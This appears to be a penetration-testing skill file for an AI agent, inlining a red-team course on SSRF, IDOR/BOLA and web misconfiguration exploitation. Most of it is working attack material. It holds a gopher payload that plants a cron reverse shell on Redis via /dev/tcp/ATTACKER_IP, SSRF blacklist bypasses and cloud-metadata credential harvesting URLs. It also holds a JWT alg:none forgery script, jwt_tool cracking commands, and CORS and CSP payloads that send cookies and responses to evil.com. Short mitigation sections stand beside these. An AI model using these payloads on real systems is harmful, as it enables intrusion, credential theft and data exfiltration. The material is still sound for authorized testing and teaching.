---
phase: "assess→exploit"
name: pt-ssrf-idor
description: SSRF attack surface, protocol weaponization, blacklist bypass, plus IDOR and misconfiguration methodology.
---

# pt-ssrf-idor — self-contained ARTEX topic skill

Source: ARTEX pentest references/ssrf-idor-misconfig.md (inlined because worker sandboxes cannot read /app/skills).

# 🔴 RED TEAM WEB EXPLOITATION COURSE
## Modules 4–6 | Offensive Security Deep Dive
### Estimated Duration: ~2 Hours

> **⚠️ ETHICAL USE DISCLAIMER**
> All techniques described in this course are for **authorized penetration testing, CTF competitions, and educational purposes only**. Using these techniques against systems without explicit written authorization is illegal and unethical. Always operate within the scope of a signed Rules of Engagement (RoE).

---

## 📋 TABLE OF CONTENTS

| Module | Topic | Duration |
|--------|-------|----------|
| [Module 4](#module-4) | Server-Side Request Forgery (SSRF) — Deep Injection II | ~40 min |
| [Module 5](#module-5) | IDOR & BOLA — Authorization Havoc | ~40 min |
| [Module 6](#module-6) | Configuration Flaw Exploitation (Web Stack) | ~40 min |

---

# MODULE 4
# 🌐 DEEP INJECTION II: SERVER-SIDE REQUEST FORGERY (SSRF)
> *"The server fetches what you tell it to — even if you shouldn't be telling it anything."*

---

## 4.1 — What Is SSRF?

**Server-Side Request Forgery (SSRF)** is a vulnerability where an attacker manipulates a server into making HTTP (or other protocol) requests on behalf of the attacker — to internal or external destinations the attacker cannot directly reach.

The server acts as a **pivot point** — a trusted proxy inside the network perimeter.

### Why Is This Critical?

| Impact | Example |
|--------|---------|
| Cloud credential theft | AWS IMDSv1 → steal IAM keys |
| Internal port scanning | Map internal services behind firewall |
| RCE via internal services | Hit Redis, Elasticsearch with no auth |
| Data exfiltration | Read internal files via `file://` |
| Bypass WAF/IP allowlists | Server is already trusted |

---

## 4.2 — SSRF Attack Surface Map

```mermaid
mindmap
  root((SSRF Entry Points))
    URL Parameters
      ?url=
      ?path=
      ?redirect=
      ?src=
    File Fetching Features
      PDF generators
      Screenshot services
      Import/webhook URLs
    API Integrations
      Webhook endpoints
      OAuth callbacks
      Image upload by URL
    Document Parsers
      XML/DTD External Entities
      SVG image processing
      HTML to PDF converters
    Headers
      X-Forwarded-Host
      Referer
      Host header injection
```

---

## 4.3 — SSRF Attack Flow (Red Team Perspective)

```mermaid
flowchart TD
    A[🔍 Identify URL-fetching feature] --> B[Probe with Burp Collaborator / interactsh]
    B --> C{Out-of-band callback received?}
    C -- YES --> D[Confirm SSRF exists]
    C -- NO --> E[Try protocol variations\nhttp:// file:// gopher:// dict://]
    E --> F{Callback received?}
    F -- YES --> D
    F -- NO --> G[Try bypass techniques\nSee Section 4.5]

    D --> H{What's the target environment?}
    H -- Cloud AWS/GCP/Azure --> I[🎯 Hit Metadata Service\nSee Section 4.6]
    H -- Internal Network --> J[🎯 Internal Port Scan\nSee Section 4.7]
    H -- Local Services --> K[🎯 Hit localhost services\nRedis, Memcache, Solr]

    I --> L[💀 Extract IAM credentials / tokens]
    J --> M[💀 Map internal topology]
    K --> N[💀 Pivot to RCE or data theft]
```

---

## 4.4 — SSRF Weaponization: Protocol Abuse

SSRF isn't limited to HTTP. Other protocols expose devastating attack surfaces:

### Protocol Cheatsheet

| Protocol | Target | Example Payload |
|----------|--------|-----------------|
| `http://` | Internal web services | `http://192.168.1.1/admin` |
| `https://` | Internal HTTPS endpoints | `https://internal-api.corp/secrets` |
| `file://` | Local file read | `file:///etc/passwd` |
| `gopher://` | Raw TCP (Redis, SMTP, etc.) | `gopher://127.0.0.1:6379/_*1%0d%0a...` |
| `dict://` | Dictionary service / port probe | `dict://127.0.0.1:22/` |
| `ftp://` | FTP bounce attack | `ftp://internal-ftp/` |
| `sftp://` | SSH/SFTP services | `sftp://127.0.0.1:22/` |

### Gopher Payload — Redis RCE

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2464%0D%0A%0A%0A*/1 * * * * bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1%0A%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2416%0D%0A/var/spool/cron%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%244%0D%0Aroot%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A
```

> 🔴 **Red Team Note:** Gopher-based Redis attacks can lead to full RCE via cron job injection. This works when Redis is running as root with no auth.

---

## 4.5 — Bypassing SSRF Defenses (Blacklist Bypass Techniques)

When a naive blacklist blocks `127.0.0.1` or `localhost`, attackers have dozens of bypass paths.

### Bypass Decision Tree

```mermaid
flowchart TD
    A[Blocked by blacklist?] --> B[Try IP encoding variants]
    B --> B1["Decimal: http://2130706433\n(127.0.0.1 → 0x7f000001 → 2130706433)"]
    B --> B2["Octal: http://0177.0.0.1"]
    B --> B3["Hex: http://0x7f000001"]
    B --> B4["IPv6: http://[::1]/ or http://[::ffff:127.0.0.1]"]

    A --> C[Try DNS-based bypasses]
    C --> C1["Use attacker-controlled DNS\nthat resolves to 127.0.0.1\n(DNS Rebinding)"]
    C --> C2["Wildcard services:\nxip.io, nip.io\nhttp://127.0.0.1.nip.io"]

    A --> D[Try redirect bypass]
    D --> D1["Host open redirect on external server:\nhttps://legit.com/redirect?to=http://169.254.169.254"]

    A --> E[Try URL parsing tricks]
    E --> E1["http://attacker.com@127.0.0.1/"]
    E --> E2["http://127.0.0.1#.attacker.com"]
    E --> E3["http://127.1/  (short form)"]
    E --> E4["http://0/  (resolves to 127.0.0.1 on Linux)"]

    A --> F[Try non-standard ports / schemes]
    F --> F1["file:///etc/passwd"]
    F --> F2["gopher:// dict:// sftp://"]
```

### Bypass Cheatsheet

```
# Standard → blocked
http://127.0.0.1/

# IP encoding variants
http://2130706433/          # decimal
http://0x7f000001/          # hex
http://0177.0.0.1/          # octal
http://127.0.1/             # shorthand
http://0/                   # Linux resolves to loopback

# IPv6 equivalents
http://[::1]/
http://[::ffff:127.0.0.1]/
http://[0000::1]/

# DNS-based
http://localtest.me/        # always resolves to 127.0.0.1
http://127.0.0.1.nip.io/

# URL parser confusion
http://attacker.com@127.0.0.1/
http://127.0.0.1%00.attacker.com/
http://localhost%09/

# HTTPS upgrade bypass
https://127.0.0.1/         # if only http:// blocked

# Open redirect chain
http://trusted.com/redir?url=http://169.254.169.254/latest/meta-data/
```

---

## 4.6 — 🎯 SSRF for Cloud Credential Harvesting

Cloud environments expose **Instance Metadata Services (IMDS)** — internal APIs that any process on the machine can query for credentials, configuration, and identity tokens.

### AWS Metadata Service (IMDSv1)

```
# The Golden URL — ALWAYS try this in AWS environments
http://169.254.169.254/latest/meta-data/

# Enumerate IAM roles
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Grab credentials for a role (replace ROLE_NAME)
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME
```

**Response (IMDSv1 — no auth required):**
```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "wJalrXUtn...",
  "Token": "AQoDYXdzEJr...",
  "Expiration": "2024-01-01T12:00:00Z"
}
```

> 💀 **These credentials can be used directly with AWS CLI or SDK to escalate privileges, exfiltrate S3 data, pivot within the cloud account — replicating the Capital One breach.**

### Cloud Metadata Endpoint Reference

```mermaid
mindmap
  root((Cloud Metadata Targets))
    AWS
      169.254.169.254/latest/meta-data/
      169.254.169.254/latest/user-data
      169.254.169.254/latest/meta-data/iam/security-credentials/
    GCP
      metadata.google.internal/computeMetadata/v1/
      169.254.169.254/computeMetadata/v1/
      Header required: Metadata-Flavor:Google
    Azure
      169.254.169.254/metadata/instance?api-version=2021-02-01
      Header required: Metadata:true
    AWS ECS
      169.254.170.2/v2/credentials/TASK_CREDENTIAL_ID
    Kubernetes
      10.0.0.1:443/api/v1/namespaces/
      kubernetes.default.svc/api/v1/secrets/
```

### IMDSv2 Bypass Attempt

AWS introduced **IMDSv2** (token-based) to defend against SSRF. However, it can sometimes still be abused:

```
# Step 1: Request a token (requires PUT with TTL header)
PUT http://169.254.169.254/latest/api/token
  X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2: Use token to query metadata
GET http://169.254.169.254/latest/meta-data/
  X-aws-ec2-metadata-token: TOKEN_FROM_STEP_1
```

> 🔴 **Red Team Note:** Some SSRF vulnerabilities allow injecting custom headers (e.g., via Gopher or CRLF injection), enabling IMDSv2 bypass. Always check if the application allows custom header forwarding.

---

## 4.7 — 🔍 Internal Port Scanning via SSRF

When direct metadata access isn't available, use SSRF to map the internal network.

### Port Scan Methodology

```mermaid
sequenceDiagram
    participant Attacker
    participant VulnApp as Vulnerable App (SSRF)
    participant Internal as Internal Network

    Attacker->>VulnApp: GET /fetch?url=http://192.168.1.1:22/
    VulnApp->>Internal: TCP connect to 192.168.1.1:22
    Internal-->>VulnApp: SSH Banner: "SSH-2.0-OpenSSH_8.2"
    VulnApp-->>Attacker: Response body / timing data → PORT OPEN

    Attacker->>VulnApp: GET /fetch?url=http://192.168.1.1:3306/
    VulnApp->>Internal: TCP connect to 192.168.1.1:3306
    Internal-->>VulnApp: Connection refused
    VulnApp-->>Attacker: Error / fast response → PORT CLOSED

    Attacker->>VulnApp: GET /fetch?url=http://192.168.1.1:9200/
    VulnApp->>Internal: TCP connect → Elasticsearch API
    Internal-->>VulnApp: {"cluster_name":"internal-prod",...}
    VulnApp-->>Attacker: 💀 Unauthenticated Elasticsearch!
```

### Common Internal Services to Target

| Port | Service | Attack Potential |
|------|---------|-----------------|
| 22 | SSH | Identify hosts |
| 80/8080/8443 | HTTP admin panels | Admin UIs (Jenkins, Tomcat) |
| 2375/2376 | Docker daemon | Container escape → host RCE |
| 3306 | MySQL | DB access if no auth |
| 5432 | PostgreSQL | DB access |
| 6379 | Redis | No-auth → RCE via Gopher |
| 8500 | Consul | Service mesh config |
| 9200/9300 | Elasticsearch | Data exfiltration |
| 10255 | Kubernetes Kubelet | Pod/node info |
| 2379 | etcd | K8s cluster secrets |
| 11211 | Memcached | Cache poisoning |

### Burp Suite Intruder SSRF Port Scan Setup

```
# Payload: iterate through ports 1-65535
GET /api/fetch?url=http://10.0.0.1:§PORT§/

# Look for:
# - Different response sizes → open port
# - Different response times → timing-based detection
# - Specific banners in response body
```

---

## 4.8 — Real-World Case Study: Capital One Breach (2019)

```mermaid
timeline
    title Capital One SSRF Attack Chain (2019)
    2019-03 : Attacker identifies SSRF in misconfigured WAF
            : Sends forged requests to AWS metadata service
    2019-03 : Extracts IAM role credentials via IMDSv1
            : No token required — instant credential dump
    2019-04 : Uses stolen credentials to list S3 buckets
            : Discovers 700+ buckets with PII data
    2019-07 : Over 100 million customer records exfiltrated
            : 140,000 SSNs, 80,000 bank account numbers
    2019-07 : Attacker brags on GitHub → arrested
            : Capital One fined $80M by OCC
```

**Lesson:** A single SSRF + IMDSv1 + over-privileged IAM role = catastrophic breach.

---

## 4.9 — SSRF Detection & Tooling

| Tool | Purpose |
|------|---------|
| **Burp Collaborator** | OOB callback detection |
| **interactsh** (ProjectDiscovery) | Open-source OOB server |
| **SSRFmap** | Automated SSRF exploitation |
| **Gopherus** | Generate Gopher payloads for Redis, MySQL, etc. |
| **ffuf** | Fuzz URL parameters for SSRF |
| **Nuclei** (ssrf templates) | Automated SSRF scanning |

---

## 4.10 — SSRF Mitigation Summary

```mermaid
flowchart LR
    A[SSRF Mitigation Layers] --> B[Network Layer]
    A --> C[Application Layer]
    A --> D[Cloud Layer]

    B --> B1[Egress firewall rules\nBlock 169.254.x.x from app servers]
    B --> B2[Network segmentation\nApps cannot reach internal services directly]

    C --> C1[Allowlist valid domains/IPs\nNOT blocklist]
    C --> C2[Disable unused URL schemes\nNo file:// gopher:// dict://]
    C --> C3[Validate & sanitize all URL inputs\nDNS resolution + IP check post-resolution]

    D --> D1[Enforce IMDSv2 on all EC2 instances]
    D --> D2[Least-privilege IAM roles]
    D --> D3[VPC endpoint policies\nBlock metadata from app subnet]
```

---
---

# MODULE 5
# 🔑 AUTHORIZATION HAVOC: IDOR & BOLA DEEP DIVE
> *"The most dangerous bugs aren't the ones that break the system — they're the ones that let you use it as someone else."*

---

## 5.1 — IDOR vs. BOLA: Understanding the Terminology

| Term | Full Name | Context |
|------|-----------|---------|
| **IDOR** | Insecure Direct Object Reference | Classic OWASP term, web apps |
| **BOLA** | Broken Object Level Authorization | OWASP API Security Top 10 — #1 Risk |

> They describe the **same fundamental flaw**: the application exposes a reference to an internal object (ID, filename, hash) and **fails to verify the requesting user is authorized to access it**.

```mermaid
flowchart LR
    A[User A\nToken: JWT-A\nUserId: 1001] -->|"GET /api/orders/5532"| B[API Server]
    C[User B\nToken: JWT-B\nUserId: 1002] -->|"GET /api/orders/5532"| B
    B --> D{Authorization\nCheck?}
    D -- "❌ NOT IMPLEMENTED" --> E[Returns order #5532\nbelonging to User A]
    D -- "✅ IMPLEMENTED" --> F[403 Forbidden]
    E -->|Received by| C
    style E fill:#ff4444,color:#fff
    style F fill:#44aa44,color:#fff
```

---

## 5.2 — The IDOR Attack Spectrum

```mermaid
mindmap
  root((IDOR Attack Vectors))
    Numeric IDs
      Sequential integers
      Predictable invoice IDs
      User/account IDs
    GUIDs & UUIDs
      Version 1 UUIDs - time-based predictable
      Leaked GUIDs in other responses
    File References
      /downloads/report_1234.pdf
      /uploads/user_5/avatar.jpg
    Hashed References
      MD5 of predictable values
      Base64-encoded IDs
    Indirect References
      Username in URL
      Email in params
      Phone number as key
    API Object References
      GraphQL node IDs
      REST resource nesting
      Batch endpoint IDs
```

---

## 5.3 — Horizontal vs. Vertical Privilege Abuse

### Horizontal Access Abuse (Same Privilege Level)

```mermaid
sequenceDiagram
    participant A as Attacker (User ID: 9999)
    participant API as API Server
    participant DB as Database

    Note over A: Legitimate request
    A->>API: GET /api/users/9999/profile
    API->>DB: SELECT * WHERE id=9999
    DB-->>API: Attacker's profile
    API-->>A: ✅ Returns own data

    Note over A: IDOR Attack
    A->>API: GET /api/users/1001/profile
    API->>DB: SELECT * WHERE id=1001
    DB-->>API: Victim's profile
    API-->>A: 💀 Returns victim data (name, email, address)
    Note over A: No ownership check performed!
```

### Vertical Access Abuse (Privilege Escalation)

```mermaid
sequenceDiagram
    participant A as Attacker (role: user)
    participant API as API Server

    Note over A: Attacker crafts admin request
    A->>API: GET /api/admin/users/list
    Note over API: Role check: missing or bypassed!
    API-->>A: 💀 Full user database returned

    Note over A: Parameter-based role escalation
    A->>API: POST /api/account/update\n{"role":"admin","userId":"9999"}
    API-->>A: 💀 {"message":"Role updated successfully"}
```

---

## 5.4 — IDOR in REST APIs: Attack Playbook

### Step 1: Enumerate Object References

```bash
# Intercept a legitimate request in Burp Suite
GET /api/v1/invoices/10045 HTTP/1.1
Authorization: Bearer eyJhbGc...

# Identify the ID parameter → 10045
# Try adjacent IDs
GET /api/v1/invoices/10044
GET /api/v1/invoices/10043
GET /api/v1/invoices/1
```

### Step 2: Automate with Burp Intruder / ffuf

```bash
# ffuf IDOR enumeration
ffuf -u "https://target.com/api/v1/invoices/FUZZ" \
     -H "Authorization: Bearer USER_A_TOKEN" \
     -w /usr/share/wordlists/numbers_1_10000.txt \
     -mc 200 \
     -fs 0

# Burp Intruder payload: numeric range 1 → 99999
# Filter: responses with size > baseline (unauthorized response size)
```

### Step 3: Cross-Account Verification

```
# Use TWO Burp accounts simultaneously (Match & Replace)
# Account A Token → normal browsing
# Account B Token → manually crafted requests to Account A's resources

# Automation: Autorize Burp Extension
# Automatically replaces Authorization header with low-priv token
# Flags responses that return 200 instead of 403
```

### Step 4: Check HTTP Methods

```
# Sometimes IDOR only exists on certain methods
GET    /api/orders/5532  → 403 Forbidden (read protected)
PUT    /api/orders/5532  → 200 OK 💀 (update not protected)
DELETE /api/orders/5532  → 200 OK 💀 (delete not protected)
PATCH  /api/orders/5532  → 200 OK 💀 (partial update not protected)
```

---

## 5.5 — IDOR in GraphQL APIs

GraphQL's flexible query model creates unique IDOR attack surfaces.

### GraphQL Introspection — Mapping the Schema

```graphql
# Dump the full schema (often enabled in production)
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    types {
      name
      fields {
        name
        args { name type { name } }
      }
    }
  }
}
```

### BOLA Attack via GraphQL Query

```graphql
# Normal request — user fetches their own order
query {
  order(id: "ord_9999") {
    id
    items
    totalAmount
    shippingAddress
  }
}

# IDOR/BOLA — fetching another user's order
query {
  order(id: "ord_0001") {
    id
    items
    totalAmount
    shippingAddress  # 💀 victim's home address returned
    user {
      email
      phone
      paymentMethods { cardLast4 }
    }
  }
}
```

### GraphQL Batching Attack (Rate Limit Bypass + IDOR Amplification)

```graphql
# Batch 1000 object requests in a SINGLE HTTP request
# Bypasses per-request rate limiting

query {
  o1: order(id: "1") { id totalAmount user { email } }
  o2: order(id: "2") { id totalAmount user { email } }
  o3: order(id: "3") { id totalAmount user { email } }
  # ... repeat for ord_1 through ord_10000
}
```

```mermaid
flowchart TD
    A[GraphQL BOLA Attack Flow] --> B[Run Introspection Query]
    B --> C[Identify object types with ID params\norder, user, document, message]
    C --> D[Test single IDOR: other user's object ID]
    D --> E{Data returned?}
    E -- YES --> F[Confirm BOLA]
    E -- NO --> G[Try alias batching\nBatch 1000 IDs in one request]
    G --> H{Batching allowed?}
    H -- YES --> I[💀 Mass data exfiltration\n1 request = 1000 records]
    H -- NO --> J[Try query depth manipulation\nNested object traversal]
    F --> K[Automate with InQL / GraphQL Voyager]
    I --> K
```

---

## 5.6 — Token Manipulation for Authorization Bypass

### JWT Attack Vectors

```mermaid
flowchart TD
    A[JWT Token Received] --> B[Decode Header + Payload\njwt.io / jwt_tool]
    B --> C{Algorithm in header?}

    C -- "alg: HS256" --> D[Try alg:none attack\nRemove signature entirely]
    C -- "alg: RS256" --> E[Try RS256→HS256 confusion\nSign with public key as HMAC secret]
    C -- "alg: none" --> F[💀 No signature validation!]

    D --> D1["Set alg:none\nRemove signature\nModify payload: role=admin"]
    D1 --> D2{Server accepts?}
    D2 -- YES --> F

    E --> E1["Change header alg to HS256\nSign with server's RSA public key\nServer verifies HMAC with same key"]
    E1 --> D2

    B --> G[Check payload claims]
    G --> H["userid, role, sub, scope\nModify and re-sign if secret known"]
    H --> I[Brute-force weak secrets\njohntheripper / hashcat on JWT]
    I --> J{Secret cracked?}
    J -- YES --> K[💀 Forge any token]

    B --> L[Check for kid header injection]
    L --> M["kid: ../../dev/null\nSign with empty string"]
    M --> D2
```

### JWT `alg:none` Attack — Hands-On

```python
import base64, json

# Original token (decoded):
header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "user_9999", "role": "user", "iat": 1700000000}

# Attack: modify role, set alg:none, strip signature
evil_header = {"alg": "none", "typ": "JWT"}
evil_payload = {"sub": "user_0001", "role": "admin", "iat": 1700000000}

def b64url(data):
    return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()

forged_token = f"{b64url(evil_header)}.{b64url(evil_payload)}."
print(f"Forged token: {forged_token}")
# Note trailing dot — empty signature accepted by vulnerable servers
```

### Other Token Manipulation Techniques

```bash
# 1. JWT Secret Brute-Force
python3 jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt

# 2. JWT Key Confusion (RS256 → HS256)
python3 jwt_tool.py TOKEN -X k -pk public_key.pem

# 3. Modify role claim and re-sign with cracked secret
python3 jwt_tool.py TOKEN -T -S hs256 -p "found_secret"

# 4. Check for kid/jku/x5u header injection
python3 jwt_tool.py TOKEN -X i   # kid injection
python3 jwt_tool.py TOKEN -X u   # jku/x5u → external key server
```

---

## 5.7 — BOLA in API Endpoints: Common Patterns

### Pattern 1: Predictable Resource Path

```
# Victim's resource discovered via normal usage
GET /api/documents/2847/download

# Attacker enumerates ±100 IDs around their own
GET /api/documents/2848/download  → 💀 another user's doc
GET /api/documents/2849/download  → 💀 another user's doc
```

### Pattern 2: Object Reference in Request Body

```json
// Normal request
POST /api/transfer
{
  "fromAccount": "ACC-9999",
  "toAccount": "ACC-EXTERNAL",
  "amount": 100
}

// IDOR — change fromAccount to victim's
POST /api/transfer
{
  "fromAccount": "ACC-0001",
  "toAccount": "ACC-ATTACKER",
  "amount": 9999
}
```

### Pattern 3: Mass Assignment BOLA

```json
// Normal profile update
PATCH /api/users/9999
{ "displayName": "hacker" }

// Mass Assignment — send unexpected privileged fields
PATCH /api/users/9999
{
  "displayName": "hacker",
  "role": "admin",
  "verified": true,
  "subscription": "enterprise",
  "creditBalance": 999999
}
```

---

## 5.8 — Real-World Case Study: Peloton API (2021) & Optus (2022)

```mermaid
timeline
    title Notable BOLA/IDOR Breaches
    2021-05 : Peloton API BOLA Discovered
            : Unauthenticated requests to /api/user/USERID
            : Returns private workout data even on private accounts
            : Affects 4M+ users
            : Fix: 3 months after disclosure
    2022-09 : Optus Australia Data Breach
            : Sequential customer IDs in unauthenticated API
            : No rate limiting, no auth check
            : 9.8M customer records exfiltrated
            : Names, DOB, passport numbers, driver licenses
    2023-01 : T-Mobile API BOLA
            : Customer account info via IDOR on PIN reset API
            : 37M accounts exposed
            : Discovered via automated enumeration
```

---

## 5.9 — Tooling for IDOR/BOLA Testing

| Tool | Purpose |
|------|---------|
| **Autorize** (Burp Extension) | Auto-test all requests with low-priv token |
| **Authz** (Burp Extension) | Similar to Autorize, matrix-based |
| **jwt_tool** | JWT testing, forgery, brute-force |
| **InQL** (Burp Extension) | GraphQL introspection & BOLA scanning |
| **GraphQL Voyager** | Visual schema exploration |
| **ffuf / Burp Intruder** | ID enumeration |
| **ParamMiner** | Discover hidden parameters |

---

## 5.10 — BOLA/IDOR Mitigation

```mermaid
flowchart LR
    A[Authorization Defense Layers] --> B[Indirect References]
    A --> C[Server-Side Checks]
    A --> D[Token Hardening]
    A --> E[Monitoring]

    B --> B1[Replace sequential IDs\nwith random UUIDs per session]
    B --> B2[Map session → resource\nNo raw DB IDs in responses]

    C --> C1[EVERY endpoint checks:\ndoes this user OWN this object?]
    C --> C2[Centralized authorization library\nNot per-developer ad-hoc checks]
    C --> C3[Deny by default policy\nExplicitly grant, never assume]

    D --> D1[Short-lived JWTs\n15min access tokens]
    D --> D2[Strong signing keys\n≥256-bit HMAC secret]
    D --> D3[Validate alg header\nExplicitly whitelist algorithms]

    E --> E1[Alert on enumeration patterns\n100+ sequential 403/404s]
    E --> E2[Log all authorization failures\nCorrelate by token/IP]
```

---
---

# MODULE 6
# ⚙️ CONFIGURATION FLAW EXPLOITATION (WEB STACK)
> *"The most dangerous vulnerability is the one the developer thought was turned off."*

---

## 6.1 — The Misconfiguration Attack Surface

```mermaid
mindmap
  root((Misconfiguration\nAttack Surface))
    CORS
      Wildcard origins
      Null origin reflection
      Trusted subdomain takeover
    Security Headers
      Missing CSP → XSS amplification
      No HSTS → SSL stripping
      Clickjacking via missing X-Frame-Options
    Directory Indexing
      Source code exposure
      Backup file disclosure
      Log file access
    Default Credentials
      Admin panels
      IoT/network devices
      Databases
      CMS installations
    Information Disclosure
      Server version headers
      Stack traces in errors
      Debug endpoints active
      Source maps exposed
    TLS/SSL Misconfigurations
      Weak cipher suites
      Self-signed certs
      Mixed content
      Old TLS versions
```

---

## 6.2 — CORS Misconfiguration Exploitation

Cross-Origin Resource Sharing (CORS) misconfigurations allow malicious websites to make authenticated cross-origin requests on behalf of a victim.

### CORS Attack Flow

```mermaid
sequenceDiagram
    participant V as Victim Browser
    participant A as Attacker Site\n(evil.com)
    participant T as Target API\n(bank.com)

    Note over V: Victim is logged into bank.com
    V->>A: Visits evil.com (via phishing)

    A->>V: Sends malicious JavaScript

    V->>T: XHR: GET /api/account/balance\n(with victim's cookies!)
    Note over T: CORS misconfiguration:\nAccess-Control-Allow-Origin: evil.com ✅\nAccess-Control-Allow-Credentials: true ✅

    T-->>V: { "balance": 94500, "accountNo": "..." }
    V->>A: POST /steal → exfiltrates victim's data

    Note over A: 💀 Account balance + details stolen
```

### CORS Misconfiguration Types

**Type 1: Wildcard with Credentials (Invalid but common miscoding)**
```http
# Server response headers — BROKEN config
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
# Note: browsers REJECT this combo — but check for reflected origins instead
```

**Type 2: Reflected Origin (Most Dangerous)**
```http
# Request
Origin: https://attacker.com

# Server blindly reflects it:
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
# 💀 Any attacker domain can read authenticated responses
```

**Type 3: Null Origin Exploitation**
```html
<!-- Sandboxed iframes send Origin: null -->
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
        src="data:text/html,
<script>
var req = new XMLHttpRequest();
req.open('GET', 'https://target.com/api/sensitive', true);
req.withCredentials = true;
req.onload = () => fetch('https://evil.com/steal?d='+req.responseText);
req.send();
</script>">
</iframe>
```

**Type 4: Subdomain Takeover → CORS Bypass**
```
# Target's CORS policy trusts:
Access-Control-Allow-Origin: https://*.target.com

# Find abandoned subdomain:
old-staging.target.com → CNAME → unregistered-provider.com
# Register unregistered-provider.com → own old-staging.target.com
# Now you ARE a trusted origin!
```

### CORS Testing Methodology

```bash
# Test 1: Reflect arbitrary origin
curl -H "Origin: https://attacker.com" \
     -H "Cookie: session=VICTIM_TOKEN" \
     -I https://target.com/api/user/profile

# Check response for:
# Access-Control-Allow-Origin: https://attacker.com  ← VULNERABLE
# Access-Control-Allow-Credentials: true

# Test 2: Null origin
curl -H "Origin: null" -I https://target.com/api/sensitive

# Test 3: Subdomain prefix/suffix bypass
curl -H "Origin: https://target.com.attacker.com" -I https://target.com/api/
curl -H "Origin: https://attackertarget.com" -I https://target.com/api/
```

---

## 6.3 — Security Headers: Exploitation of Missing Defenses

### Header Attack Matrix

```mermaid
flowchart TD
    A[Security Header Audit] --> B[Content-Security-Policy]
    A --> C[X-Frame-Options / frame-ancestors]
    A --> D[Strict-Transport-Security]
    A --> E[X-Content-Type-Options]
    A --> F[Referrer-Policy]
    A --> G[Permissions-Policy]

    B --> B1{Missing or weak?}
    B1 -- Missing --> B2[💀 XSS unrestricted\nNo inline script blocking]
    B1 -- "unsafe-inline present" --> B3[💀 CSP bypass via inline]
    B1 -- "unsafe-eval present" --> B4[💀 DOM XSS via eval]

    C --> C1{Missing?}
    C1 -- YES --> C2[💀 Clickjacking attack\nOverlay transparent iframe\non login/transfer forms]

    D --> D1{Missing?}
    D1 -- YES --> D2[💀 SSL Stripping attack\nMITM downgrades to HTTP\nSteals session cookies]

    E --> E1{Missing?}
    E1 -- YES --> E2[💀 MIME-type sniffing\nUpload HTML as image\nBrowser executes as HTML/XSS]

    style B2 fill:#ff4444,color:#fff
    style B3 fill:#ff6600,color:#fff
    style C2 fill:#ff4444,color:#fff
    style D2 fill:#ff4444,color:#fff
    style E2 fill:#ff6600,color:#fff
```

### Clickjacking PoC (X-Frame-Options Missing)

```html
<!DOCTYPE html>
<html>
<head>
  <style>
    iframe {
      width: 1000px; height: 700px;
      position: absolute; top: 0; left: 0;
      opacity: 0.0001;  /* invisible but clickable */
      z-index: 2;
    }
    .decoy {
      position: absolute; top: 290px; left: 210px;
      z-index: 1; font-size: 20px; font-weight: bold;
    }
  </style>
</head>
<body>
  <!-- Victim sees "Win a Prize!" button -->
  <div class="decoy">🎁 Click here to WIN A PRIZE! 🎁</div>

  <!-- Invisible bank transfer form overlaid on top -->
  <iframe src="https://bank.com/transfer?to=ATTACKER&amount=5000">
  </iframe>
</body>
</html>
```

### CSP Bypass Techniques

```javascript
// CSP policy: script-src 'self' https://cdn.jsdelivr.net
// Bypass: find JSONP endpoint on whitelisted CDN
// https://cdn.jsdelivr.net/npm/...?callback=alert(1)//

// CSP policy: script-src 'nonce-RANDOM123'
// Bypass: inject into existing nonce'd script (DOM injection)
// Find: <script nonce="RANDOM123"> var data = USER_INPUT; </script>
// Inject: USER_INPUT = "1; fetch('https://evil.com?c='+document.cookie)//"

// CSP with 'unsafe-eval':
// Bypass: Angular template injection, Vue template injection
// {{constructor.constructor('fetch("//evil.com?"+document.cookie)')()}}

// CSP policy: script-src 'self'
// Bypass: find open redirect on same origin
// <script src="/redirect?url=data:,alert(1)//"></script>
```

---

## 6.4 — Directory Indexing & Information Disclosure

### Information Disclosure Attack Chain

```mermaid
flowchart TD
    A[Recon Phase] --> B[Check for Directory Listing]
    B --> C{Indexing enabled?}
    C -- YES --> D[Browse /backup/ /admin/ /config/ /logs/]
    D --> E[Find: .bak .old .zip .sql .env files]
    E --> F[Download & analyze]
    F --> G[Extract: DB credentials, API keys,\nsource code, user data]

    C -- NO --> H[Check common sensitive paths]
    H --> H1[/.git/ directory exposed?]
    H --> H2[/.env file accessible?]
    H --> H3[/phpinfo.php active?]
    H --> H4[/server-status Apache?]
    H --> H5[/actuator/ Spring Boot?]
    H --> H6[/api-docs Swagger/OpenAPI?]

    H1 --> I[💀 git clone → full source code]
    H2 --> J[💀 DB passwords, API secrets]
    H3 --> K[💀 PHP config, server info]
    H4 --> L[💀 Active connections, internal IPs]
    H5 --> M[💀 Heap dumps, env vars, endpoints]
    H6 --> N[💀 Full API schema for further attacks]

    style I fill:#ff4444,color:#fff
    style J fill:#ff4444,color:#fff
    style M fill:#ff4444,color:#fff
```

### Git Repository Exposure Exploitation

```bash
# Detect exposed .git directory
curl -I https://target.com/.git/HEAD
# HTTP/1.1 200 OK  → 💀 GIT REPO EXPOSED

# Automated extraction with git-dumper
pip install git-dumper
git-dumper https://target.com/.git/ ./target-repo

# Analyze extracted repository
cd target-repo
git log --oneline          # commit history
git show HEAD              # latest commit
grep -r "password\|secret\|api_key\|token" .
git stash list             # stashed changes (often contain secrets)

# Older commits may contain deleted secrets
git log --all --full-history -- "*.env"
